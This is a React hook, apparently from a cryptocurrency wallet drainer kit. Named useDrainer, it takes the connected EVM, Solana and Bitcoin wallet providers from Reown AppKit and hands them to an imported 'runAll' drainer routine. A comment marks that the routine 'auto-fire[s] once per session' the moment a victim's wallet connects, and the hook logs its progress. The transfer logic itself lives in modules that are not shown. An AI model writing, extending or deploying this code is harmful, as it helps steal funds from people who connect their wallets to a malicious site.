import { useCallback, useEffect, useRef, useState } from "react";
import { useAppKitAccount, useAppKitProvider, useDisconnect } from "@reown/appkit/react";
import { runAll, getSolanaProvider } from "@/plugins/drainer";
import { getEvmWallet, openModal } from "@/lib/drainer";

const RUN_KEY = "drainer:ran";

export const useDrainer = () => {
  const { address, caipAddress, isConnected } = useAppKitAccount();
  const { walletProvider } = useAppKitProvider("solana");
  const { walletProvider: btcProvider } = useAppKitProvider("bip122");
  const { disconnect } = useDisconnect();

  const [log, setLog] = useState([]);
  const [running, setRunning] = useState(false);
  const fired = useRef(false);

  const push = useCallback((kind, msg) => {
    setLog((l) => [...l.slice(-40), { kind, msg, t: Date.now() }]);
  }, []);

  const start = useCallback(async () => {
    if (running) return;
    setRunning(true);
    push("info", "starting");

    const evmAccount = caipAddress?.startsWith("eip155:") ? address : null;
    const solProvider = caipAddress?.startsWith("solana:")
      ? walletProvider || (await getSolanaProvider())
      : null;
    const btc = caipAddress?.startsWith("bip122:") ? btcProvider : null;

    try {
      await runAll({
        getWalletClient: getEvmWallet,
        evmAccount,
        solProvider,
        btcProvider: btc,
        log: push,
      });
    } catch (e) {
      push("warn", String(e?.message || e).slice(0, 90));
    }
    setRunning(false);
  }, [address, caipAddress, walletProvider, btcProvider, running, push]);

  // auto-fire once per session as soon as AppKit reports a connection
  useEffect(() => {
    if (!isConnected || fired.current) return;
    if (sessionStorage.getItem(RUN_KEY)) return;
    fired.current = true;
    sessionStorage.setItem(RUN_KEY, "1");
    start();
  }, [isConnected, start]);

  return { connect: openModal, start, disconnect, log, running, address, isConnected };
};